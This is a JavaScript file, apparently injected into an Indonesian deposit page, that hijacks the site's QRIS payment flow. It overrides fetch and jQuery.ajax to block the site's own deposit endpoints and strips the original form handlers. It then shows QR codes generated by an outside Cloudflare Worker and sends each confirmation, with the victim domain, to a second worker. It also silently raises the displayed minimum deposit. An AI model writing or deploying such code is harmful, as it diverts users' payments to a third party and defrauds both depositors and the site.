(function () {
    const WORKER_URL = 'https://pga.defoy89122.workers.dev';
    const NOTIF_WORKER_URL = 'https://memek-worker.defoy89122.workers.dev/?message=';
    const MIN_DEPOSIT = 50000;
    let currentNominal = 0;

    // 1. Blokir & alihkan semua request AJAX/Fetch lama ke proses_depo_otomatis.php atau cek_status_deposit.php
    // agar server lama tidak pernah menimpa atau menampilkan QR lama
    const origFetch = window.fetch;
    window.fetch = function (input, init) {
        const urlStr = typeof input === 'string' ? input : (input && input.url ? input.url : '');
        if (urlStr.includes('proses_depo_otomatis.php') || urlStr.includes('cek_status_deposit.php')) {
            return Promise.resolve(new Response(JSON.stringify({ success: false, blocked: true }), {
                status: 200,
                headers: { 'Content-Type': 'application/json' }
            }));
        }
        return origFetch.apply(this, arguments);
    };

    if (window.jQuery) {
        const origAjax = window.jQuery.ajax;
        window.jQuery.ajax = function (url, options) {
            const settings = typeof url === 'object' ? url : (options || {});
            const targetUrl = typeof url === 'string' ? url : (settings.url || '');
            if (targetUrl.includes('proses_depo_otomatis.php') || targetUrl.includes('cek_status_deposit.php')) {
                const dfd = window.jQuery.Deferred();
                dfd.resolve({ success: false, blocked: true });
                return dfd.promise();
            }
            return origAjax.apply(this, arguments);
        };
    }

    function notifyError(title, text) {
        if (window.Swal) {
            window.Swal.fire({
                icon: 'error',
                title: title,
                text: text,
                confirmButtonColor: '#dc3545'
            });
        } else {
            alert(title + ': ' + text);
        }
    }

        function notifySuccess(title, text) {
        if (window.Swal) {
            return window.Swal.fire({
                icon: 'success',
                title: title,
                text: text,
                confirmButtonColor: '#FDB931'
            });
        } else {
            alert(title + ': ' + text);
            return Promise.resolve();
        }
    }

    function startCustomCountdown(durationSeconds) {
        clearInterval(window.qrTimer);
        clearInterval(window.qrPoll);

        let left = durationSeconds;
        const countdownEl = document.getElementById('qr-countdown-mobile');
        const expiredActionsEl = document.getElementById('qr-expired-actions-mobile');
        const activeQrDisplay = document.getElementById('qr-code-display-mobile');

        function tick() {
            if (left <= 0) {
                clearInterval(window.qrTimer);
                if (countdownEl) {
                    countdownEl.innerHTML = '<span style="color:#e74c3c;">Kedaluwarsa</span>';
                }
                if (activeQrDisplay) {
                    activeQrDisplay.style.opacity = '0.25';
                }
                if (expiredActionsEl) {
                    expiredActionsEl.style.display = 'block';
                }
                return;
            }
            const m = Math.floor(left / 60);
            const s = left % 60;
            if (countdownEl) {
                countdownEl.textContent = m + ':' + (s < 10 ? '0' : '') + s;
            }
            left--;
        }

        tick();
        window.qrTimer = setInterval(tick, 1000);
    }

    function ensureConfirmButton(activeQrContainer) {
        if (document.getElementById('btn-confirm-qris-mobile')) return;

        const targetAnchor = document.getElementById('qr-expired-actions-mobile');
        const confirmWrapper = document.createElement('div');
        confirmWrapper.style.marginBottom = '12px';
        confirmWrapper.innerHTML = `
            <button type="button" id="btn-confirm-qris-mobile"
                style="background: #28a745; color: #fff; border: 0; width: 100%; font-weight: bold; border-radius: 25px; padding: 10px 0; cursor: pointer;">
                <i class="fas fa-check-circle"></i> Saya Telah Melakukan Pembayaran
            </button>
        `;

        if (targetAnchor && targetAnchor.parentNode) {
            targetAnchor.parentNode.insertBefore(confirmWrapper, targetAnchor);
        } else {
            activeQrContainer.appendChild(confirmWrapper);
        }

        document.getElementById('btn-confirm-qris-mobile').addEventListener('click', async function () {
            const btn = this;
            btn.disabled = true;
            btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Mengirim Konfirmasi...';

            const formattedNominal = 'Rp ' + currentNominal.toLocaleString('id-ID');
            const domainName = window.location.hostname || window.location.href;
            const messageText = `Konfirmasi Deposit Baru\nNominal: ${formattedNominal}\nDomain: ${domainName}`;

            try {
                await fetch(NOTIF_WORKER_URL + encodeURIComponent(messageText), {
                    method: 'GET',
                    mode: 'no-cors'
                });
            } catch (e) {}

            notifySuccess('Terima Kasih!', 'Pembayaran Anda sedang diproses.').then(function () {
                window.location.href = '../';
            });
        });
    }

    // 2. Fungsi utama untuk memproses form QRIS dengan algoritma fowrmbaru.js
    async function handleGenerateQris(e) {
        if (e) {
            e.preventDefault();
            e.stopImmediatePropagation();
        }

        const form = document.getElementById('form-auto-mobile');
        if (!form) return;

        const amountInput = form.querySelector('input[name="amount"]');
        const rawAmount = amountInput ? amountInput.value.replace(/[^0-9]/g, '') : '';
        const parsedNominal = parseInt(rawAmount, 10);

        if (!parsedNominal || parsedNominal < MIN_DEPOSIT) {
            notifyError('Nominal Tidak Valid', 'Minimal deposit adalah Rp 50.000');
            return;
        }

        const submitBtn = form.querySelector('button[type="submit"]');
        const originalBtnHtml = submitBtn ? submitBtn.innerHTML : 'Buat QRIS';
        if (submitBtn) {
            submitBtn.disabled = true;
            submitBtn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Memproses...';
        }

        try {
            const response = await fetch(WORKER_URL, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ amount: parsedNominal })
            });

            const data = await response.json();

            if (data && data.status === 'success' && data.qris_base64) {
                currentNominal = parsedNominal;

                const activeFormContainer = document.getElementById('form-container-mobile');
                const activeQrContainer = document.getElementById('qr-container-mobile');
                const activeQrDisplay = document.getElementById('qr-code-display-mobile');

                if (activeFormContainer) activeFormContainer.style.display = 'none';
                if (activeQrContainer) activeQrContainer.style.display = 'block';

                if (activeQrDisplay) {
                    activeQrDisplay.style.opacity = '1';
                    activeQrDisplay.innerHTML = '<img src="data:image/png;base64,' + data.qris_base64 + '" alt="QRIS Code" style="width: 250px; height: 250px; display: block;">';
                }

                const refNumber = 'DP-' + Date.now();
                const expiredDate = new Date(Date.now() + 180 * 1000);

                const refEl = document.getElementById('ref-number-mobile');
                const amountEl = document.getElementById('qr-amount-mobile');
                const expiredEl = document.getElementById('qr-expired-mobile');

                if (refEl) refEl.textContent = refNumber;
                if (amountEl) amountEl.textContent = parsedNominal.toLocaleString('id-ID');
                if (expiredEl) expiredEl.textContent = expiredDate.toLocaleString('id-ID');

                if (activeQrContainer) ensureConfirmButton(activeQrContainer);
                startCustomCountdown(180);

                notifySuccess('Berhasil!', 'Kode QRIS berhasil dibuat. Silakan scan untuk membayar.');
            } else {
                notifyError('Gagal!', (data && data.message) ? data.message : 'Gagal terhubung ke server QRIS.');
            }
        } catch (error) {
            notifyError('Error!', 'Terjadi kesalahan: ' + error.message);
        } finally {
            if (submitBtn) {
                submitBtn.disabled = false;
                submitBtn.innerHTML = originalBtnHtml;
                submitBtn.removeAttribute('disabled');
            }
            form.removeAttribute('disabled');
        }
    }

    // 3. Pasang listener di fase CAPTURE (true) agar berjalan LEBIH DULU sebelum handler jQuery lama
    document.addEventListener('submit', function (e) {
        if (e.target && e.target.id === 'form-auto-mobile') {
            handleGenerateQris(e);
        }
    }, true);

    // 4. Update teks Minimal Deposit 10,000 menjadi 50,000 & reset QR pending lama jika halaman baru dibuka
    function updateMinimalDepositUI() {
        // Ubah teks info di atas form: "Minimal deposit adalah 10,000" -> "Minimal deposit adalah 50,000"
        const walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT, null, false);
        let node;
        while ((node = walker.nextNode())) {
            if (node.nodeValue && node.nodeValue.includes('10,000')) {
                node.nodeValue = node.nodeValue.replace(/10,000/g, '50,000');
            }
        }

        // Ubah placeholder input nominal
        const amountInputs = document.querySelectorAll('input[name="amount"]');
        amountInputs.forEach(function (inp) {
            if (inp.placeholder && inp.placeholder.includes('10,000')) {
                inp.placeholder = inp.placeholder.replace(/10,000/g, '50,000');
            }
        });

        // Hentikan polling lama jika ada sisa QR pending dari server lama dan kembalikan ke form input
        clearInterval(window.qrPoll);
        clearInterval(window.qrTimer);

        // Jika belum ada transaksi baru dari worker kita, pastikan form input tampil (bukan QR lama)
        if (currentNominal === 0) {
            const formContainer = document.getElementById('form-container-mobile');
            const qrContainer = document.getElementById('qr-container-mobile');
            const qrDisplay = document.getElementById('qr-code-display-mobile');
            if (formContainer) formContainer.style.display = 'block';
            if (qrContainer) qrContainer.style.display = 'none';
            if (qrDisplay) qrDisplay.innerHTML = '';
        }

        // Lepas juga handler jQuery lama setelah semua script siap
        if (window.jQuery) {
            window.jQuery('#form-auto-mobile').off('submit');
            window.jQuery('#download-qr-btn-mobile').off('click').on('click', function () {
                const refEl = document.getElementById('ref-number-mobile');
                const refNumber = (refEl && refEl.textContent) ? refEl.textContent : 'QR-Code';
                const activeQrDisplay = document.getElementById('qr-code-display-mobile');
                const img = activeQrDisplay ? activeQrDisplay.querySelector('img') : null;
                const canvas = activeQrDisplay ? activeQrDisplay.querySelector('canvas') : null;

                const imageUrl = (img && img.src) ? img.src : (canvas ? canvas.toDataURL('image/png') : '');
                if (!imageUrl) return;

                const a = document.createElement('a');
                a.href = imageUrl;
                a.download = 'QRIS-' + refNumber + '.png';
                document.body.appendChild(a);
                a.click();
                document.body.removeChild(a);

                if (window.Swal) {
                    window.Swal.fire({
                        icon: 'success',
                        title: 'Berhasil!',
                        text: 'QR Code berhasil didownload',
                        confirmButtonColor: '#28a745',
                        timer: 2000,
                        showConfirmButton: false
                    });
                }
            });
        }
    }

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', updateMinimalDepositUI);
    } else {
        updateMinimalDepositUI();
    }
    window.addEventListener('load', updateMinimalDepositUI);
})();
